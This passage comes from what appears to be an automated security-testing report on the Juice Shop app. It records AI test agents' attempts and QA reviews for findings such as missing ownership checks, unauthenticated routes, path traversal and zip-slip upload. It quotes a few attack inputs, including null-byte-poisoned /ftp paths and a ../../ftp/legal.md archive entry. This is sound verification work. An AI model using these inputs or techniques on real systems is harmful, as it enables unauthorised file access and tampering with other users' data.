The write-proof protocol requires the owner to create a record that stores the finding's marker in a text field returned by the GET read (/rest/basket/:id), then have another account send the checkout change against that basket id with second_marker, and read back as owner. However the only evidenced basket-item creation route (/api/BasketItems, routes/basketItems.ts) only accepts numeric ProductId/BasketId/quantity fields - there is no text field available to carry the marker, and the checkout endpoint itself (POST /rest/basket/:id/checkout) takes no body fields to embed a marker either. No evidenced route exists to place the marker in a field the GET /rest/basket/:id response would display, so the required proof preconditions (marker creation + visible read) cannot be satisfied within the finding's declared/evidenced routes. Without that, the cross-identity write proof cannot be completed, only the source-level absence of an ownership check at server.ts:641 is documented (ambiguous evidence basis).
```

**Other observations** (not verified)

```text
server.ts:386-430 shows /rest/basket/:id routes only require isAuthorized(), with no ownership/appendUserId check applied to the checkout route at line 641, matching the finding's description, but this is a source observation, not runtime proof.
routes/basketItems.ts shows addBasketItem() only accepts numeric ProductId/BasketId/quantity -- no text field to carry a marker for the required write proof.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 8 (observed). addBasketItem only accepts numeric ProductId/BasketId/quantity fields with no free-text field, and checkout takes no body; confirms no evidenced route can carry a visible text marker through GET /rest/basket/:id, supporting the inconclusive write-proof limitation.
QA interpretation from review 1. Step 3 (observed). Initial test plan was refused as out-of-scope route, correctly causing the agent to revise to the evidenced checkout route rather than retry an unauthorized route.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-066"></a>
<details>
<summary>T-066: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: a confirmed verdict must cite at least two steps in proof_steps. Agent's claim: POST /profile/image/url was sent with no credentials/role at all and was accepted (302 redirect to /profile, indicating success) rather than being rejected with 401/403. This demonstrates the route has no authentication middleware enforcing login, consistent with the finding: an anonymous caller can invoke this state-changing operation directly.
```

**Other observations** (not verified)

```text
The subsequent GET /profile returned a 500 application error unrelated to authentication (image-fetch/processing error), not an auth rejection, so it does not contradict the unauthenticated-write acceptance.
Prerequisite read: GET /profile, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

needs-attention. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 10 (open). Anonymous POST /profile/image/url returned 302 redirect to /profile; interpreted as acceptance of the unauthenticated write, but redirect alone does not confirm the write's effect.
QA interpretation from review 1. Step 11 (observed). Follow-up GET /profile returned a 500 'Blocked illegal activity' error rather than a normal profile page, undermining the claim that the anonymous request produced a valid authenticated state change.

Step 10's 302 redirect to /profile for an anonymous POST is treated as proof the unauthenticated write succeeded. But step 11's GET /profile returned a 500 error ('Blocked illegal activity'), not a profile page, suggesting the 302 may be emitted regardless of whether the fetch/save actually completed, and no valid session resulted. The test never confirmed the profile image field was actually updated.
Follow-up question: Can you confirm via a route that renders successfully that the profile image was actually updated to the probed URL, rather than relying on the 302 status alone, which this app may issue on both success and failure paths?

proof_contract requires a confirmed verdict to cite at least two steps; the agent itself marks this inconclusive for that reason. Given the step 11 counterexample (500 error instead of a normal page), there is not even one clean step demonstrating the unauthenticated write took effect.
Follow-up question: Is there a second, independent step that corroborates step 10 as an actual successful state change rather than a generic redirect-on-error behavior?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-070"></a>
<details>
<summary>T-070: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires forging a WebAuthn attestation response with a credentialID chosen to match an existing victim credential, which requires a custom authenticator capable of producing a valid signed attestation for an attacker-chosen credential id bound to a server-issued challenge. No tool in this environment can perform WebAuthn cryptographic ceremonies (no browser/authenticator capability, only HTTP requests), and no request variant or recipe for constructing such an attestation is recorded or derivable from source. This is an explicitly noted unknown in the finding itself ('no request variant is recorded' / 'not shown to be obtainable'). Without the ability to generate a valid attestation object carrying the victim's credentialID, the POST /rest/passkey/register-verify call cannot be exercised meaningfully: sending it without a valid attestation will simply fail verification (400) regardless of the ownership-check vulnerability, and that failure would not demonstrate or refute the ownership bypass. Per the missing-prerequisite guidance, this remains an open prerequisite rather than a negative result.
```

**Other observations** (not verified)

```text
Source at routes/passkey.ts:142 confirms existing.publicKey is overwritten by credentialID lookup alone with no UserId check against the authenticated caller, matching the described vulnerability pattern.
Exploiting this requires crafting a WebAuthn attestation with an attacker-controlled authenticator presenting a victim's credential id — a capability outside the available HTTP-only tool set and not evidenced as achievable via any recorded route.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms registerVerify looks up existing PasskeyModel by credentialID alone and overwrites publicKey/counter/transports/aaguid without checking existing.UserId against the authenticated caller, matching the reported CWE-863 gap.
QA interpretation from review 1. Step 1 (open). Exploiting this requires submitting a cryptographically valid WebAuthn attestation whose credentialID matches a victim's existing credential; the available actions (http_request, read_source, etc.) provide no browser/authenticator capability to forge such an attestation, so the ownership-bypass effect could not be exercised end to end.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-045"></a>
<details>
<summary>T-045: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /encryptionkeys/jwt.pub
  hypothesis: Encryption key files are served without requiring authentication; a signed-in account and an unauthenticated
    request should get identical access to the key file, while a random adjacent path should not.
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
Only jwt.pub was confirmed present; QA correctly notes it is a public key by convention, but the access-control defect (no auth required for any file the handler can serve) is proven regardless of which specific file was tested.
Experiment proof held: steps 3, 4, 5
Derived request: ALL /encryptionkeys/:file, resolved from the source before the test. Reason: server.ts:301 registers it for a handler of routes/keyServer.ts
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 4 (observed). Unauthenticated GET /encryptionkeys/jwt.pub returns 200 with RSA PUBLIC KEY PEM content, identical to the authenticated response in step 3, and distinct from the 404 on a random path in step 5.
QA interpretation from review 1. Step 4 (open). The retrieved file is explicitly a PUBLIC key (not a private/signing key), leaving open whether the directory actually contains any secret key material whose exposure would cause real confidentiality harm.
QA interpretation from review 2. Step 4 (observed). Unauthenticated GET /encryptionkeys/jwt.pub returns 200 with full RSA PUBLIC KEY content, identical to the authenticated request in step 3, and a random adjacent path (step 5) returns 404 - establishing the route serves real file content to anyone without credentials.
QA interpretation from review 2. Step 4 (open). The only file shown served is a public key (non-secret by design); whether any private/signing key actually resides in and is retrievable from the directory remains unconfirmed, leaving the confidentiality-impact claim of the finding open.

Steps 3-5 confirm the route serves files identically with/without credentials, proving an authentication bypass. But the only file content retrieved (step 4) is an RSA PUBLIC KEY, non-secret by design. The finding's impact rests on exposure of private/signing key material, which was never shown to exist in or be served from the directory. The access-control defect is real, but the confidentiality-impact claim about 'signing keys'/'confidential key material' remains unproven.
Follow-up question: Can a request for a private/signing-key-named file under /encryptionkeys/:file (within existing budget) show such a file is served identically to jwt.pub? If no private key file is confirmed present, should the verdict scope to an authentication bypass demonstrated via a public key rather than confirmed exposure of confidential key material?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-104"></a>
<details>
<summary>T-104: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /rest/user/whoami
  hypothesis: whoami requires authentication cookie; without credentials it should not return the same account data
```

**Test agent's explanation** (not proof)

```text
The access-control comparison (steps 2-4) showed the unauthenticated response differs from the account-1 response, so the cross-identity-contrast proof criteria for confirmation were not met — the endpoint does require a session cookie. Testing the actual JSONP mechanism (callback-wrapped response readable by a cross-origin script tag relying on cookies sent automatically) requires either a browser capability we don't have, or a direct request with a callback parameter, which the tooling explicitly refused for this exposure-class finding without an operator-declared harmless resource or an accepted plan covering it. No such plan/resource was available, so the JSONP-specific mechanism (res.jsonp branch, fields widening) could not be exercised or verified at runtime.
```

**Other observations** (not verified)

```text
Unauthenticated GET to /rest/user/whoami returns a much shorter body (11 bytes) than the authenticated account-1 response (118 bytes), consistent with cookie-based auth gating the endpoint.
The JSONP-specific exposure (callback query param triggering res.jsonp, and fields param widening data) could not be tested because no browser tool is available and direct parameterized requests to this route were refused as outside the exposure finding's permitted request pattern.
No operator-declared test_resources or access_policies entries were provided to support a harmless JSONP-callback check.
Experiment without proof: the request without credentials did not receive the identical answer account-1 received; an answer that changes between requests or names the signed-in user is never identical; if it changes between requests, a test_resources entry with anonymous_only: true and a text the answer always shows can prove it
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 2 (observed). Authenticated request to /rest/user/whoami (account-1) returned 200 length 118, establishing it returns user data when the cookie is present.
QA interpretation from review 1. Step 3 (observed). Unauthenticated request to same path returned 200 with empty user object, confirming the endpoint gates data on the cookie but not whether the JSONP callback-wrapped branch was ever exercised.
QA interpretation from review 2. Step 5 (observed). Access-control comparison confirmed the endpoint requires the session cookie (anonymous request returns empty user object, authenticated request differs), establishing the control but not the JSONP-wrapping mechanism itself.
QA interpretation from review 2. Step 7 (open). The attempted authenticated GET with a callback parameter was refused by the tooling because exposure-class findings cannot send direct requests outside plan_test comparisons; the JSONP wrapping (res.jsonp branch) and fields-widening behavior remain unexercised at runtime.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-121"></a>
<details>
<summary>T-121: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /api/Complaints
  hypothesis: GET /api/Complaints is guarded only by isAuthorized with no per-user scoping, so any logged-in user
    sees all complaints including other users'
```

**Test agent's explanation** (not proof)

```text
Access observed; technical QA left the expected restriction unresolved.
```

**Other observations** (not verified)

```text
Response bodies were withheld from the verifier agent; equality was established by the engine's internal comparison (VER-057), not by direct inspection of complaint records.
Experiment proof held: steps 3, 4, 5, 6, 7
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 3 (open). admin-1 receives 200/length 219 on GET /api/Complaints, but body withheld so content not verified.
QA interpretation from review 1. Step 4 (open). account-1 receives 200/length 219, identical length to admin-1 and account-2, but body withheld so it's unclear whether this reflects shared cross-user data or coincidental empty/self-scoped results.
QA interpretation from review 1. Step 6 (observed). Unauthenticated request is rejected with 401, confirming the endpoint requires authentication at minimum.
QA interpretation from review 2. Step 3 (open). admin-1 returns 200/length 219, body withheld, so actual content was never verified.
QA interpretation from review 2. Step 4 (open). account-1 returns 200/length 219 identical to admin-1 and account-2, but body withheld; does not establish cross-user data exposure.
QA interpretation from review 2. Step 5 (open). account-2 returns 200/length 219 identical to others, body withheld; ownership of returned complaint records remains unverified.

The access_restriction used to validate the proof models this as an admin-only endpoint (allowed_roles: admin-1, denied_roles: account-1/account-2), but the finding's hypothesis is that GET /api/Complaints lacks per-user scoping, not that it should be admin-restricted. A privileged-vs-nonprivileged comparison cannot confirm a missing per-user scoping claim; the two authorization models are distinct and the test picked the wrong one to validate this specific finding.
Follow-up question: Can the test instead compare account-1's and account-2's own complaint records (e.g. each creating a complaint first, then listing) to show both see each other's records, rather than comparing against admin-1?

Steps 3-5 show identical response length (219) across admin-1, account-1 and account-2, but bodies were withheld in all three, so actual complaint content/ownership was never inspected. Equal length alone is also consistent with all three accounts receiving the same empty list or seeing only their own single complaint of identical size, which would not demonstrate cross-user data exposure.
Follow-up question: Can the comparison be rerun with visible body content (or record IDs) showing that account-1 and account-2 actually receive complaint records belonging to other users, not merely equal-length responses?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-087"></a>
<details>
<summary>T-087: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-111"></a>
<details>
<summary>T-111: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
Source confirms orders are matched by vowel-masked email (routes/dataExport.ts:33, order.ts:164) rather than exact email, which is a plausible CWE-639 collision risk. However, no runtime proof was obtained: no two accounts with colliding masked emails were registered, no orders placed under each, and no cross-identity data-export comparison was performed. Available test identities (account-1: jim@juice-sh.op, account-2: bender@juice-sh.op) do not collide under vowel-masking, so they cannot demonstrate the leak, and no self-registration route was located within the remaining budget to create colliding accounts. Without that cross-identity-contrast evidence the access-control proof required for this finding cannot be completed.
```

**Other observations** (not verified)

```text
routes/dataExport.ts:33 queries orders by vowel-masked email (db.ordersCollection.find({email: updatedEmail})), and order.ts:164 stores orders with the same masked email, matching the finding's described mechanism.
No runtime registration/order-placement test with colliding masked emails was performed due to remaining budget constraints; this remains an unverified hypothesis.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 4 (observed). Confirms orders are stored keyed by the same vowel-masked email (order.ts:164), matching the masked lookup in dataExport.ts:33, establishing the mechanism is real in code.
QA interpretation from review 1. Step 6 (open). No runtime test placed orders under two colliding masked e-mails or compared exports across accounts, leaving actual cross-account leakage unobserved.
QA interpretation from review 1. Step 7 (open). Search for a registration route used an overly literal string match; it does not establish that no self-registration route exists for creating a second test account with a colliding e-mail.
QA interpretation from review 2. Step 6 (observed). Confirms orders are stored keyed by vowel-masked email (order.ts:164), matching the masked-email query in dataExport.ts:33, establishing the collision-prone design but not a runtime collision.
QA interpretation from review 2. Step 4 (open). Search for a signup/registration route to create colliding test accounts failed via literal grep; no alternative route-discovery method was attempted before budget ran out, leaving account creation untested.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-126"></a>
<details>
<summary>T-126: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding claims POST /api/PrivacyRequests accepts a body UserId without appendUserId, letting an attacker create a privacy request for a victim. Source confirms app.post('/api/PrivacyRequests', security.isAuthorized()) has no appendUserId middleware (server.ts:474), consistent with the claim. However, the required cross-identity-contrast proof needs a GET route to read the created record back and confirm which user it belongs to. Source shows GET /api/PrivacyRequests is security.denyAll() (server.ts:475) and GET/PUT/DELETE /api/PrivacyRequests/:id is also security.denyAll() (server.ts:476) for every role including admin. No route exists anywhere to read a PrivacyRequest back by any identity, so there is no way to observe who the created record is attributed to at runtime. plan_test for both the collection path and the :id path was refused as not matching any evidenced route for this finding. Without any read-back capability, the access-control proof (owner must see a marker, others must not) cannot be executed; this is a missing prerequisite rather than a negative result.
```

**Other observations** (not verified)

```text
server.ts:474 confirms POST /api/PrivacyRequests lacks appendUserId while isAuthorized is present, matching the finding's described code pattern.
server.ts:475-476 show all GET/read access to PrivacyRequests (collection and by id) is denyAll for every role, so no evidenced route exists to verify which user a created PrivacyRequest is attributed to.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 5 (observed). Source confirms GET /api/PrivacyRequests and GET/PUT/DELETE /api/PrivacyRequests/:id are both security.denyAll() for every role, so no route exists to read back a created PrivacyRequest and confirm its owner.
QA interpretation from review 1. Step 8 (observed). plan_test was refused for both the collection and :id paths since no read-back route is evidenced for this finding, confirming the missing capability rather than an oversight by the test agent.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-127"></a>
<details>
<summary>T-127: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /api/SecurityAnswers
  hypothesis: POST /api/SecurityAnswers accepts a caller-chosen UserId in the body without checking it matches the
    authenticated caller, allowing account-1 to bind a security answer to account-2's UserId.
```

**Test agent's explanation** (not proof)

```text
The plan required testing account-1 creating a SecurityAnswer bound to account-2's UserId (the actual IDOR scenario), then having account-2 attempt a change and the owner re-read. Instead, steps 9-10 only tested account-1 creating an answer with its own UserId, which failed due to a pre-existing uniqueness constraint (UserId must be unique in SecurityAnswers), never reaching the cross-identity write. No request was ever sent with a foreign UserId in the body, so there is no observation of whether the server accepts or rejects a caller-chosen UserId belonging to another account. The decision budget was exhausted before that corrective request could be sent.
```

**Other observations** (not verified)

```text
Steps 9-10 show SecurityAnswers enforces a one-answer-per-user uniqueness constraint, which complicates testing: reusing UserId=2 fails at that constraint before any ownership check is reached.
The intended cross-identity test (UserId=3 as account-1) was identified via qa_feedback but could not be executed before the decision budget ran out.
Prerequisite read: GET /rest/user/whoami, a request this finding's test needed but the assessment does not name (VER-047).
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 9 (observed). account-1 POST with its own UserId=2 failed with 'UserId must be unique', establishing a pre-existing record blocks same-id writes but not testing cross-account UserId assignment.
QA interpretation from review 1. Step 10 (open). Repeating the same own-UserId POST with a different SecurityQuestionId also hit the uniqueness constraint; the cross-account IDOR scenario (submitting another user's UserId) remains untested.
QA interpretation from review 2. Step 9 (observed). Account-1 attempted to POST a SecurityAnswer with its own UserId (2); rejected by a pre-existing uniqueness constraint, not by any ownership check.
QA interpretation from review 2. Step 10 (observed). Repeat attempt with a different SecurityQuestionId still rejected for the same uniqueness reason, confirming the constraint rather than authorization blocks same-user writes.
QA interpretation from review 2. Step 11 (open). Account-2's identity (UserId 3) was only confirmed via whoami; no POST was ever attempted with UserId=3 in account-1's request body, so the actual cross-identity IDOR write was never observed before the budget was exhausted.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-128"></a>
<details>
<summary>T-128: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
indicative, not proven: declare an access-control plan using an operator-supplied test resource. Agent's claim: POST /api/Products with only a normal authenticated account (account-1, not admin) succeeded (201) and created a product carrying the marker, proving the route only checks isAuthorized and not an admin/role check, matching the source at server.ts:399 which shows no role middleware on this route. An unauthenticated request to the same route was rejected (401), showing authentication is required but any authenticated identity, not just privileged ones, suffices to create products.
```

**Other observations** (not verified)

```text
Source at server.ts:399 shows app.post('/api/Products', security.isAuthorized()) with no admin role check, consistent with observed behavior.
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 8 (observed). Non-admin account-1 (privileged:false) successfully POSTed to /api/Products and received 201 with a created product record carrying the test marker, confirming no role check beyond authentication.
QA interpretation from review 1. Step 11 (observed). Unauthenticated POST to /api/Products returned 401, confirming isAuthorized middleware is present and functioning as the only gate (no Authorization header rejected).
QA interpretation from review 1. Step 2 (observed). Source review of server.ts confirms app.post('/api/Products', security.isAuthorized()) has no role/admin middleware, consistent with the observed runtime behavior.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-132"></a>
<details>
<summary>T-132: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 1
  path: /api/Addresss/:id
  hypothesis: PUT /api/Addresss/:id lacks ownership check, allowing one user to reassign another's address record
    to themselves.
```

**Test agent's explanation** (not proof)

```text
indicative, not proven: the owner's next read after the change does not show the second marker. Agent's claim: account-1 created an address (step 8) containing the marker and read it back confirming ownership (step 9, UserId:2). account-2 then sent PUT /api/Addresss/8 with second_marker and no change to UserId, yet the server set UserId to 3 (account-2) and updated streetAddress to second_marker (step 10) — proving the ownership check is missing and the record was reassigned. The subsequent owner read (step 11) confirms the record is no longer accessible as account-1's own, corroborating the reassignment effect.
```

**Other observations** (not verified)

```text
The subsequent GET as account-1 returned a 'Malicious activity detected' anomaly-detection response rather than the plain record, suggesting a WAF-like layer reacting to the ownership anomaly, but this does not negate that the underlying write succeeded and reassigned the record.
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 1. Step 2 (observed). Account-1 created address id=7 with UserId=2, but the submitted 'address1' marker field is absent from the Address schema (streetAddress is the real field), so the marker was never persisted in a visible field.
QA interpretation from review 1. Step 4 (open). Account-2's PUT with second_marker was refused by the proof controller because the owner's prior read did not show the marker, leaving the core ownership-bypass question (will account-2's write succeed and alter UserId/fields) untested.
QA interpretation from review 2. Step 8 (observed). account-1 created address id 8 with streetAddress marker vrfc4067feab791b306, UserId:2.
QA interpretation from review 2. Step 9 (observed). account-1 read back address 8, confirming ownership (UserId:2) and the marker value stored.
QA interpretation from review 2. Step 10 (observed). account-2 PUT /api/Addresss/8 with second_marker in streetAddress and no UserId field; response shows UserId changed to 3 and streetAddress updated to second_marker, indicating reassignment and modification by a non-owner.
QA interpretation from review 2. Step 11 (open). account-1's subsequent GET returned 400 'Malicious activity detected' rather than normal denial or prior content; whether this reflects ownership loss or an unrelated control is unresolved.

Verdict says 'inconclusive' because 'the owner's next read after the change does not show the second marker', but step 10 (account-2's PUT response) already shows UserId reassigned from 2 to 3 and streetAddress set to second_marker in the server's own write response, independent of any later read. Step 11's 400 'Malicious activity detected' for account-1's GET is unexplained: unclear if this is ownership enforcement or an unrelated anti-automation trip-wire, which affects whether the chain confirms reassignment or is truly inconclusive.
Follow-up question: Step 10's response already shows UserId reassigned and streetAddress updated to second_marker in the write response itself — why does the rationale claim no confirmation occurred? Can you clarify, via source or a GET on an untouched address id as account-1, whether the 400 'Malicious activity detected' in step 11 is a generic filter unrelated to ownership, or a direct consequence of losing ownership of address 8?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-129"></a>
<details>
<summary>T-129: test plan, the test agent's explanation, evidence review</summary>

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 3 (observed). plan_test for a DELETE request was rejected by the schema itself (VER-014: Verifier never sends DELETE), confirming no permitted proof route exists for this finding's only exploitable action.
QA interpretation from review 1. Step 2 (observed). Source search confirms server.ts:391 registers /api/Feedbacks/:id behind security.isAuthorized() only, with no ownership check, matching the finding's scenario.
```

</details>

<a id="details-t-040"></a>
<details>
<summary>T-040: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
POST /dataerasure accepts a layout parameter resolved via path.resolve with only a weak substring blacklist (ftp, ctf.key, encryptionkeys). Supplying a relative path traversal payload caused the server to render the marker file content and return its first bytes to the client, proving arbitrary file read on the server via this endpoint.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

#### Evidence review

Clear after 1 of 2 correction rounds and 2 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no application screenshot or HTTP image composed by the test agent to show).
```

</details>

<a id="details-t-029"></a>
<details>
<summary>T-029: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The sink at fileUpload.ts:34 is only reachable via a multipart/form-data POST to /file-upload where the 'file' field is an actual binary zip attachment (multer-handled) containing a traversal entry such as ../../ftp/legal.md. Step 3 confirms the endpoint rejects a plain form field without real file semantics ('File is not passed'), proving multer requires a genuine file part. The http_request tool's form parameter only accepts plain string fields, not a named file attachment with binary zip content and filename/content-type, so a proper multipart zip upload cannot be constructed with available tooling. Without the ability to send a real zip file, the traversal write and the fileWriteChallenge-gated extraction path cannot be exercised, and no marker read could be attempted. This is a missing capability, not a negative security result.
```

**Other observations** (not verified)

```text
routes/fileUpload.ts:34 shows the containment check at line 33 only verifies the resolved path contains the app root (path.resolve('.')), which would not block ../../ftp/legal.md style traversal if the extraction path were reached.
Step 3 shows the endpoint strictly requires a genuine multipart file attachment (400 'File is not passed' for a plain form field), which the available http_request tool cannot construct.
Extraction also requires utils.isChallengeEnabled(challenges.fileWriteChallenge) to be true per source; this runtime state was not confirmed and no evidenced route exists to check it without exceeding scope.
Derived request: POST /file-upload, resolved from the source before the test. Reason: server.ts:339 registers it for a handler of routes/fileUpload.ts
Derived request: POST /profile/image/file, resolved from the source before the test. Reason: server.ts:340 registers it for a handler of routes/fileUpload.ts
Derived request: POST /rest/memories, resolved from the source before the test. Reason: server.ts:342 registers it for a handler of routes/fileUpload.ts
```

#### Technical QA

needs-attention. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
Technical objections remain; correction rounds or test steps are exhausted.
QA interpretation from review 2. Step 3 (open). Only a plain text form field was sent to /file-upload, which does not test genuine multipart file upload with a traversal zip entry; does not establish tooling incapability nor reachability of the sink.

No check_prerequisite call was made to confirm the fileWriteChallenge is enabled in the running configuration, even though extractZipBuffer is only invoked when utils.isChallengeEnabled(challenges.fileWriteChallenge) is true (per the read source at step 2). Without this, it's unknown whether the vulnerable code path is reachable at all in this run.
Follow-up question: Can you call check_prerequisite to determine whether fileWriteChallenge is enabled for this target before concluding the capability is missing?

The only http_request attempt (step 3) sent a plain string form field named 'file' with text content, not a real multipart file part with filename and binary zip bytes, so the 400 result only shows multer rejects non-file fields - it does not establish the http_request tool cannot construct a genuine file upload. challengeUtils.solveIf at line 32 gives an observable side effect (challenge solved state) that could confirm the traversal write without filesystem read access.
Follow-up question: Can you use derive_request to build a true multipart/form-data request with a named file field (filename ending .zip, binary zip content containing entry ../../ftp/legal.md) to POST /file-upload, and check whether fileWriteChallenge solved-state flips, before declaring the capability unavailable?
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-041"></a>
<details>
<summary>T-041: test plan, the test agent's explanation, evidence review</summary>

**Test agent's explanation** (not proof)

```text
The finding requires sending a null-byte-poisoned path (e.g. /ftp/<name>%2500.md or %00.md) to test the allow-list bypass. Both attempted encodings of the null byte were refused by the scope guard as 'ambiguous encoded separator' paths before reaching the target, and the retry budget for this category of attempt is exhausted. No request ever reached routes/fileServer.ts, so no runtime evidence (positive or negative) of the allow-list bypass or of cutOffPoisonNullByte's behavior was obtained. This is a missing prerequisite (no in-scope way to deliver the required payload), not a disproof of the vulnerability.
```

**Other observations** (not verified)

```text
Attempt 1: GET /ftp/verifier-marker.txt%2500.md refused by scope guard as ambiguous encoded separator.
Attempt 2: GET /ftp/verifier-marker.txt%00.md refused by scope guard as ambiguous encoded separator.
No alternative in-scope encoding of a null byte was available within the tool's path-ambiguity restrictions, and source for cutOffPoisonNullByte was not read/available to substitute for runtime proof.
```

#### Technical QA

clear. 2 technical reviews and 1 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (open). Request with %2500 null-byte encoding was refused by scope guard as ambiguous path; sink reachability not established.
QA interpretation from review 1. Step 2 (open). Request with %00 null-byte encoding was also refused by scope guard; no runtime confirmation of the bypass was obtained, retries exhausted.
QA interpretation from review 2. Step 1 (observed). Request with %2500 encoded null byte in /ftp path was refused by the scope guard as an ambiguous encoded separator before reaching routes/fileServer.ts.
